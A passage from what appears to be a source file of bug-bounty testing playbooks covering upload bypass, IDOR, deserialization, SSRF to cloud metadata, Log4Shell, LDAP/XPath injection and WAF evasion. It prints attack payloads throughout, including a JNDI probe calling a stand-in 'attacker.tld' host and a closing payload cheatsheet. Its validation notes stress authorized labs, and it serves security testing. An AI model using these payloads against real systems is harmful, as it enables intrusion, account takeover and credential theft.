- Extension bypass: `.php`, `.phtml`, `.php5`, `.phar`, `.pht`, `.inc`, `.htaccess`, trailing dot/space, semicolon (`.php;.jpg`), double extension (`shell.php.jpg`), case (`.pHp`), unicode/overlong, null byte (`shell.php%00.jpg`).
- Content-Type spoof: `image/png`, `image/svg+xml`, `application/pdf`.
- Magic bytes: prepend `GIF89a;` before PHP; polyglot JPEG/PHP.
- Metadata preserved: EXIF comment, SVG `<script>` (XSS), PDF JS.
- Archive: zip slip (`../../`), symlinks, decompression bombs.
- Image processing: ImageTragick MVG, SVG XXE/SSRF.
- Filename injection: path traversal in name, CRLF in name, command injection in processing pipeline.
- Storage: guess upload URL, test direct access, try `.htaccess` (Apache) / `web.config` (IIS).
- MIME sniffing: `X-Content-Type-Options: nosniff` missing.

**Validation:** upload a harmless web shell (`<?php echo 7*7; ?>`) in an authorized lab; or prove stored XSS via SVG/HTML. Do not leave webshells.
"""),

"race-conditions": ("Race Condition Playbook", "race,business-logic,concurrency", r"""
**Targets:** coupon redemption, gift cards, withdrawals, votes/likes, follow, password reset, OTP verification, invite acceptance, seat/stock booking, account creation, refunds, anti-spam.

**Techniques**
- **Single-packet attack:** send 20-30 requests in one TCP packet (last-byte synchronization in Burp Repeater / Turbo Intruder `race.py`).
- **Parallel requests:** HTTP/2 multiplexing, last-byte sync.
- **Limit overrun:** send more than the allowed number simultaneously.
- **Time-of-check to time-of-use:** interleave validation and action requests (e.g. change email + confirm).
- **Connection warming / HTTP/2 single packet:** reduces jitter.
- Use idempotency-key testing: missing keys, different payload same key.

**Tools:** Burp Turbo Intruder, custom Python with `aiohttp`/`h2`, Caido.

**Validation:** demonstrate actual state change beyond allowed limits (e.g. 2 coupons applied twice, 2 withdrawals). Minimal scale, clean up.
"""),

"mass-assignment": ("Mass Assignment / API Parameter Tampering Playbook", "mass-assignment,api,idor", r"""
**Approach:** capture an update/create request, add fields that exist on the model but aren't intended to be user-controlled.

**Field guesses**
```
role, roles, is_admin, isAdmin, admin, is_staff, active, verified, email_verified,
account_type, plan, tier, credits, balance, price, amount, status, owner, ownerId,
user_id, userId, tenant_id, permissions, scopes, features, limits, discount, trial,
created_at, deleted_at, locale, password, password_hash, mfa_enabled, approved
```

**Variants**
- Nested objects: `{"user":{"role":"admin"}}`, arrays, dot/bracket notation (`user[role]=admin`).
- JSON vs form-encoded differences, PUT vs PATCH, `X-HTTP-Method-Override`.
- Duplicate keys (`{"role":"user","role":"admin"}`), case variations (`Role`, `ROLE`).
- Hidden fields from GET responses, OpenAPI schemas, JS models, GraphQL mutations.

**Tools:** Burp Intruder, `param-miner`, `mass-assignment` custom scripts.

**Validation:** show privilege escalation or unauthorized modification on your own test account; revert state after proof.
"""),

"idor-bola": ("IDOR / BOLA Testing Playbook", "idor,bola,access-control", r"""
**Locate object references:** numeric IDs, UUIDs, slugs, hashes, filenames, email/phone, order numbers, invoice IDs, tenant IDs, nested object graphs.

**Tests**
- Horizontal: swap ID with another account you own; try sequential ±1.
- Hidden fields leaked in JS, API responses, emails, PDF exports, sitemaps.
- UUID v1 timestamp/randomness? leaked UUIDs from other endpoints? GraphQL `node(id:)`.
- Nested routes: `/users/1/orders/2` vs `/users/2/orders/2`; mixed path/body/header IDs.
- Batch endpoints: array of IDs, `?ids=`, `filter[id]`.
- Method swapping: GET blocked but POST/PUT accessible; v1 vs v2 auth differences.
- Wrapping tricks: `id[]=1`, `{"id":1}`, duplicate params, case sensitivity, trailing slash, `..;`.

**Validation:** demonstrate reading/modifying another account's data. Mask PII in report.
"""),

"business-logic": ("Business Logic Flaws Playbook", "business-logic,logic", r"""
**Workflow mapping:** signup → verify → onboarding → purchase → refund → support → delete. Draw states; find skips and replays.

**Classic bugs**
- Price manipulation: negative quantity, currency confusion, client-supplied price, integer overflow, decimal rounding.
- Coupons/gift cards: stacking, reuse, cross-user, expiry bypass, case/whitespace.
- Checkout: payment status spoofing, skip payment step, zero-amount order, currency swap.
- Subscription: trial abuse, plan downgrade/upgrade, proration, cancellation race.
- Refunds: refund after use, partial refund > paid, refund other order.
- Limits: unlimited invitations, storage, messages; rate-limit bypass via headers (`X-Forwarded-For`), case, unicode.
- Access: friend-only content without friendship, private post via direct URL.
- Abusing notifications/emails: spam, reset poisoning, invite acceptance after revocation.

**Validation:** minimal proof; quantify business impact honestly (e.g. $ value, number of accounts affected).
"""),

"password-reset": ("Password Reset & OTP Attack Playbook", "auth,password-reset,otp", r"""
**Reset token issues:** predictable/weak token, short expiry, not rotated after use, token leaked in Referer, token valid after email change, token in response/logs, reusability.

**Host header injection:** poison reset link via `Host`, `X-Forwarded-Host`, `X-Original-URL` if reset URL uses request headers.

**Flows:** email enumeration via response timing/messages, reset for unverified email, account takeover via shared/alias emails, token bound to user vs session.

**OTP/MFA bypasses**
- Response manipulation (change `"success":false`), status codes.
- Brute force without rate limit, OTP reuse, OTP valid for other accounts (email parameter swap), null/0 values, expired OTP.
- Step skipping: direct access to post-OTP route, fallback endpoints.
- Rate-limit bypass: X-Forwarded-For rotation, encoding, different endpoints, graphql batching.
- Backup codes: predictable/static.
- MFA disable without re-auth; session not invalidated.

**Validation:** perform takeover on your own second account only; document exact steps.
"""),

"session-management": ("Session Management Playbook", "session,cookies,auth", r"""
**Checks**
- Cookie attributes: `Secure`, `HttpOnly`, `SameSite`, `Domain`/`Path` scope.
- Session fixation: set session before login and check if rotated.
- Session invalidation: logout does not invalidate server-side; password change leaves sessions alive.
- Token entropy/predictability (sequential, timestamp, JWT claims).
- IDOR of session IDs, session in URL, caching of authenticated pages (`Cache-Control`).
- Remember-me: persistent token weaknesses, cookie forgery.
- Multiple sessions allowed; concurrent login behavior.
- CSRF: state-changing GET, missing/weak token, SameSite absent, token not tied to user.

**Validation:** show account takeover or unauthorized access using session flaws on your own test accounts.
"""),

"deserialization": ("Insecure Deserialization Playbook", "deserialization,rce,java,php,python", r"""
**Identify** serialized inputs: Java `rO0AB`, `aced0005`; PHP `O:`, `a:`, `s:`; .NET `AAEAAAD/////`; Python pickle `\x80`; Ruby `Marshal`; JSON with `__type`, `$type`; YAML (`!!python/object`).

**Sinks:** cookies, view state, message queues, API bodies, RMI/JMX, cache keys, import/export files.

**Tools**
- Java: ysoserial (`CommonsCollections`, `Spring`, `Hibernate`), marshalsec, JNDI (log4shell).
- .NET: ysoserial.net (`ObjectDataProvider`, `WindowsIdentity`, `PSObject`, `TypeConfuseDelegate`).
- PHP: PHPGGC (`Laravel/RCE`, `Symfony/RCE`, `Monolog/RCE`), phar metadata.
- Python: pickle RCE, PyYAML `load()`.
- Ruby: Marshal gadgets.
- Node: node-serialize (`_$$ND_FUNC$$_`), `serialize-javascript`.

**Validation:** DNS/HTTP OOB callback or harmless command (`id`/`nslookup`) in authorized lab. Do not weaponize beyond proof.
"""),

"default-creds-misconfig": ("Default Credentials, Debug & Misconfiguration Playbook", "defaults,misconfig,debug", r"""
**High-value targets**
- Admin panels: `/admin`, `/manage`, `/console`, `/actuator`, `/server-status`, `/phpinfo.php`, `/debug`, `/metrics`.
- Default creds: router/IoT, Jenkins, Tomcat manager, Grafana, Kibana, RabbitMQ, Redis, MongoDB, Elasticsearch, phpMyAdmin, adminer, Jupyter, Airflow, Docker API.
- Files: `.env`, `.git/config`, `wp-config.php`, `config.json`, `backup.zip`, `.DS_Store`, `swagger.json`.
- Cloud: open S3/GCS buckets, Azure blobs, exposed Metadata endpoints.
- Framework debug: Django DEBUG=True, Laravel Ignition, Symfony profiler, Rails dev, Next.js source maps, GraphQL playground, Spring Boot actuator `/env`, `/heapdump`.

**Method:** content discovery (ffuf/feroxbuster with custom wordlists), Google/GitHub dorks, portscan, version-based CVEs (nuclei), directory listing, HTTP methods (`OPTIONS`, `TRACE`).

**Validation:** prove access to administrative functionality/data with minimal footprint; report exact endpoint.
"""),

"subdomain-takeover": ("Subdomain Takeover Playbook", "subdomain-takeover,dns,recon", r"""
**Detection:** dangling CNAMEs to unclaimed services — S3, GitHub Pages, Heroku, Azure (`*.azurewebsites.net`, `cloudapp.azure.com`), Shopify, Fastly, CloudFront, Netlify, Vercel, Surge, Zendesk, Tumblr, WordPress.com, Agora, Cargo, Unbounce, Statuspage, Readthedocs, Pantheon, Sendgrid.

**Steps**
1. Enumerate subdomains (subfinder, amass, crt.sh, DNS brute).
2. Resolve CNAMEs and fingerprints (`dnsx`, `subzy`, `nuclei -t takeovers`).
3. Confirm NXDOMAIN + service error page ("NoSuchBucket", "There isn't a GitHub Pages site here", 404).
4. Claim the resource in a **safe lab-owned account** and serve only a harmless verification file/token to prove control.

**Other DNS issues:** dangling NS/MX, zone transfer, subdomain wildcard, typosquats, SPF/DKIM/DMARC weaknesses (spoofing).

**Validation:** prove control of the dangling host with static harmless content (unique token). Remove it after reporting.
"""),

"secrets-leak": ("Secret & Source Leakage Playbook", "secrets,osint,recon", r"""
**Places to look**
- JS bundles + source maps (`*.js.map`), webpack chunks, runtime configs, inline scripts.
- `.git/` (HEAD, config, index), `.env`, `.svn`, backups (`.bak`, `.old`, `.zip`, `~`).
- npm/package registries, Docker Hub image layers, GitHub public repos and gists, CI logs.
- Postman publics, Swagger/OpenAPI, Firebase config, Android/iOS binaries (apk/ipa, strings).
- Error messages, stack traces, analytics IDs, public task trackers/README.

**Dorks**
- GitHub: `org:target "api_key"`, `"Authorization: Bearer"`, `filename:.env`, `password`, `secret`, `token`.
- Google: `site:target.com ext:json`, `inurl:env`, `site:pastebin.com target`.
- Sourcegraph/grep.app search; trufflehog/gitleaks; nuclei exposed-secrets templates.

**Validation:** confirm the credential is live with a *read-only, minimal* API call; do not exfiltrate data. Report scope & remediation (revoke/rotate).
"""),

"csp-clickjacking": ("CSP / Clickjacking / Client-Side Defence Bypass Playbook", "csp,clickjacking,client-side", r"""
**Clickjacking:** check `X-Frame-Options` and CSP `frame-ancestors`. Test `<iframe src="https://target">`; frame-busting JS bypass; double framing; pointer-events tricks. PoC: HTML overlay requiring user click.

**CSP weaknesses**
- Missing CSP / `unsafe-inline` / `unsafe-eval` / wildcard sources / `data:` allowed.
- JSONP endpoints and Angular libraries when `script-src 'self'` exists.
- `base-uri` missing → injected `<base>`.
- `strict-dynamic` bypass via allowed gadgets; nonce reuse/predictable nonces.
- Report-only mode doesn't block.
- Exfil via `<link rel=prefetch>`, DNS, `window.open`, image/script tags.

**postMessage:** no origin check, targetOrigin `*`, listener with `eval`/`innerHTML`, iframe origin trust, window.opener leaks.

**Other:** tabnabbing (`rel=noopener`), DOM clobbering, dangling markup injection, Trusted Types absent.

**Validation:** clickjacking PoC HTML or CSP-bypass XSS proof.
"""),

"ldap-xpath": ("LDAP & XPath Injection Playbook", "ldap,xpath,injection", r"""
**LDAP filters** — input injected into `(uid=USER)` style filters:
```
*
*)(uid=*))(|(uid=*
admin)(&)
*)(|(password=*
*)(|(cn=*
```
Auth bypass: username `*` password `*`; brute-force via boolean/time heuristics. Check ANNONYMOUS bind, null bind, LDAP injection in search filters, sorting, AD group queries.

**XPath** — input in XPath expressions:
```
' or '1'='1
' or 1=1 or '1'='1
x' or count(../*)=1 or 'a'='a
' or substring('abc',1,1)='a
```
Auth bypass in XML-backed auth; error-based enumeration of nodes/values.

**Where:** enterprise SSO/LDAP login pages, user search, AD integrations, XML document queries, SOAP.

**Validation:** bypass auth on your own second account or enumerate a harmless node.
"""),

"waf-bypass": ("WAF & Input Filter Bypass Playbook", "waf,bypass,encoding", r"""
**Identify WAF:** response headers (`Server`, `cf-ray`, `X-Sucuri-ID`), error pages, 403 signature, cookies, DNS/CNAME to WAF provider.

**Techniques**
- Encoding: URL double/triple encode, unicode, HTML entities, base64, UTF-16/UTF-7, overlong UTF-8.
- Case and whitespace fuzzing, tabs/newlines, comments (`/**/`, `--`, `#`), backticks, scientific notation.
- JSON quirks: duplicate keys, unicode escapes, `\u0000`, content-type switching (`text/plain` vs `application/json`), charset confusion.
- Parameter pollution, HPP, `;` vs `&`, array syntax, multipart/file upload boundary tricks.
- Header tricks: `X-Original-URL`, `X-Rewrite-URL`, `X-Forwarded-For`, `Content-Encoding: gzip`, chunked bodies.
- DNS/alternate hostnames, direct origin IP (bypass CDN), HTTP/1.0, HTTP/2.

**Tools:** wafw00f, Burp Intruder, nuclei `-t waf-bypass`, custom fuzz lists.

**Validation:** confirm the payload reaches the app (response diff) and prove the underlying bug.
"""),

"api-testing": ("API Security Testing Playbook", "api,rest,openapi", r"""
**Discovery**
- Swagger/OpenAPI at `/swagger`, `/openapi.json`, `/v2/api-docs`, `/docs`, `/redoc`, `/api-docs`.
- GraphQL, gRPC reflection, Postman collections, mobile traffic, JS bundles.
- Enumerate versions, staging hosts, API gateway paths (`/api/v1`, `/internal`, `/admin`).

**Checks**
- Auth on every method & object (BOLA/BFLA).
- Broken authentication: token entropy/JWT/OAuth, API keys in URLs.
- BOPLA/excessive data exposure: inspect full response vs docs.
- Mass assignment and parameter pollution.
- Rate limits and resource consumption (pagination `limit=`, regex, big payloads).
- HTTP verb tampering, method override, content-type switching.
- CORS, cache headers, error verbosity, debug endpoints.
- Business flow abuse (API6).

**Tools:** Burp, ffuf, kiterunner, nuclei, mitmproxy, postman.

**Validation:** reproducible request/response with impact.
"""),

"webhooks": ("Webhook Security Playbook", "webhooks,api,hooks", r"""
**Checks**
- Signature verification: missing `X-Hub-Signature`, weak HMAC, timing-safe compare, secret leaked.
- Replay: no timestamp/nonce validation; replay old valid webhooks.
- SSRF: webhook URL points to internal services; redirects allowed.
- URL validation bypass: allowlist bypass, DNS rebinding, `http://127.0.0.1@allowed`.
- Header injection / CRLF in webhook config.
- Event type confusion, missing idempotency → duplicate actions.
- Delivery to internal hosts via registered URL, e.g. cloud metadata.
- Exposed webhook secret/endpoint in JS.

**Validation:** send your own test event with valid/invalid signature to a webhook you control (or use the platform's test button).
"""),

"cloud-metadata": ("Cloud Metadata & SSRF Chaining Playbook", "cloud,ssrf,metadata", r"""
**Endpoints**
- AWS IMDSv1: `http://169.254.169.254/latest/meta-data/` (iam/security-credentials/<role>), user-data.
- AWS IMDSv2: `PUT /latest/api/token` with `X-aws-ec2-metadata-token-ttl-seconds`.
- GCP: `http://metadata.google.internal/computeMetadata/v1/` header `Metadata-Flavor: Google`.
- Azure: `http://169.254.169.254/metadata/instance?api-version=2021-01-01` header `Metadata: true`.
- DigitalOcean: `http://169.254.169.254/metadata/v1/`.
- Alibaba: `http://100.100.100.200/latest/meta-data/`.
- Oracle: `http://192.0.0.192/opc/v1/`.
- K8s: `https://kubernetes.default.svc`, service account token at `/var/run/secrets/kubernetes.io/serviceaccount/token`.

**SSRF to creds chain:** find URL fetch → redirect/allowlist bypass → metadata hit → temporary credentials → verify minimal read-only permission (e.g. STS get-caller-identity) → report. Do not use the credentials beyond proof.

**Also:** ECS task metadata `169.254.170.2`, Lambda env vars, Cloud Run `metadata.google.internal`, Docker socket `http://localhost:2375/`, Redis/etcd/Consul.
"""),

"log4j-jndi": ("JNDI / Log4Shell & Java Attack Playbook", "log4j,jndi,java", r"""
**Log4Shell (CVE-2021-44228)** probes (authorized labs): `${jndi:ldap://attacker.tld/a}`, obfuscations `${${lower:j}ndi:ldap://...}`, `${jndi:${lower:l}${lower:d}a${lower:p}://...}`, `${jndi:rmi://...}`.

**Injection points:** User-Agent, X-Api-Version, X-Forwarded-For, username, search strings, error messages, chat messages, headers logged by Java middleware.

**Detection:** run DNS/HTTP/LDAP listener (Interactsh); check for callbacks. Test with harmless `${java:version}` lookups in some contexts.

**Related Java attacks**
- Spring4Shell (CVE-2022-22965): class.module.classLoader bind on Tomcat WAR.
- Spring Cloud Function SpEL: `spring.cloud.function.routing-expression`.
- Actuator: `/actuator/env`, `/heapdump`, `/gateway/routes`.
- JNDI in other libs (fastjson, XStream, Hessian).

**Validation:** OOB DNS callback only; never load remote classes. Report exact header/param + affected component.
"""),

"email-security": ("Email, SPF/DKIM/DMARC & Mail Injection Playbook", "email,spoofing,dmarc", r"""
**Injection:** newline injection into email fields (`%0a`, `%0d%0a`) to add headers/CC/BCC; SMTP header injection via name fields, contact forms, password reset emails.

**Domain email posture (defensive report material):** check SPF (`v=spf1`), DMARC (`v=DMARC1; p=none/quarantine/reject`), DKIM selectors, weak `~all`/`?all`. Tools: `dig`, `emhua`, mailspoof, mxtoolbox.

**Auth flows:** reset poisoning via Host header, email verification bypass (change email + confirm), alias/plus addressing abuse, unicode homoglyphs in email, IDN.

**Validation:** show header injection with a received test email you control, or DMARC misconfig evidence. Do not spoof third parties maliciously.
"""),

"mobile-recon": ("Mobile App Recon & Static Analysis Playbook", "mobile,android,ios,recon", r"""
**Android**: `apktool d app.apk`, `jadx-gui`, `apksigner verify`, `aapt dump badging`, `unzip` for assets; look for hardcoded keys, endpoints, Firebase URLs, API keys, exported components (`AndroidManifest.xml`), deep links, WebView settings, network security config, `apk` source strings.

**iOS**: unzip IPA, `class-dump`, `strings`, `otool`, Info.plist, entitlements, embedded frameworks; check ATS config, URL schemes, keychain access groups.

**Dynamic (lab device)**: Burp/mitmproxy interception with system cert, Frida SSL pinning bypass, objection, root/jailbreak detection bypass, `adb shell` data inspection (`shared_prefs`, databases), logs.

**Backend impact:** often mobile APIs are weaker — hidden endpoints, old versions, weak auth tokens, IDOR, debug flags enabled only in mobile builds.

**Rules:** only test apps you're authorized on; use test accounts and lab devices.
"""),

"report-writing": ("Vulnerability Report Writing Playbook", "reporting,hackerone,bugcrowd", r"""
**Structure that gets triaged fast**
1. **Title** — impact-driven: "IDOR on /api/orders lets any user read other customers' order history".
2. **Summary** — 2-3 sentences: what, where, who can exploit, impact.
3. **Affected asset(s)** — exact URLs/hosts/versions.
4. **Severity** — CVSS 3.1 vector + score + justification; map to program VRT.
5. **Steps to reproduce** — numbered, copy-paste requests (or curl), test accounts, minimal.
6. **Evidence** — raw request/response, screenshots, video for complex flows. Redact PII.
7. **Impact** — business consequences (confidentiality/integrity/availability, accounts, money, data volume).
8. **Remediation** — specific fix + defense-in-depth.
9. **Duplication check** — search Hacktivity/known reports; mention novelty.

**Pro tips:** reproduce on a clean session, show two accounts where needed, quantify affected records, avoid scanner-only reports, mention chain potential, attach PoC script if helpful, keep it concise — triage clarity beats length.
"""),

"payloads-cheatsheet": ("Universal Payload Cheatsheet", "cheatsheet,payloads", r"""
**Quick universal probes**
```
'"><svg/onload=alert(1)>
' OR '1'='1'-- -
{{7*7}} ${7*7} <%= 7*7 %>
; id
../../etc/passwd
http://127.0.0.1:80/
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
{"$ne":null}
{"role":"admin","is_admin":true}
*)(uid=*))(|(uid=*
%0d%0aSet-Cookie:x=y
```

**Toolbox:** Burp Suite (Repeater/Intruder/Collaborator), nuclei, ffuf, dalfox, sqlmap, interactsh, jwt_tool, wpscan, graphql-cop, httpx, katana, gau.

**Workflow:** map surface → hypothesize flaw → minimal probe → prove impact → capture evidence → report. Never skip the "why it matters" step.
"""),
}
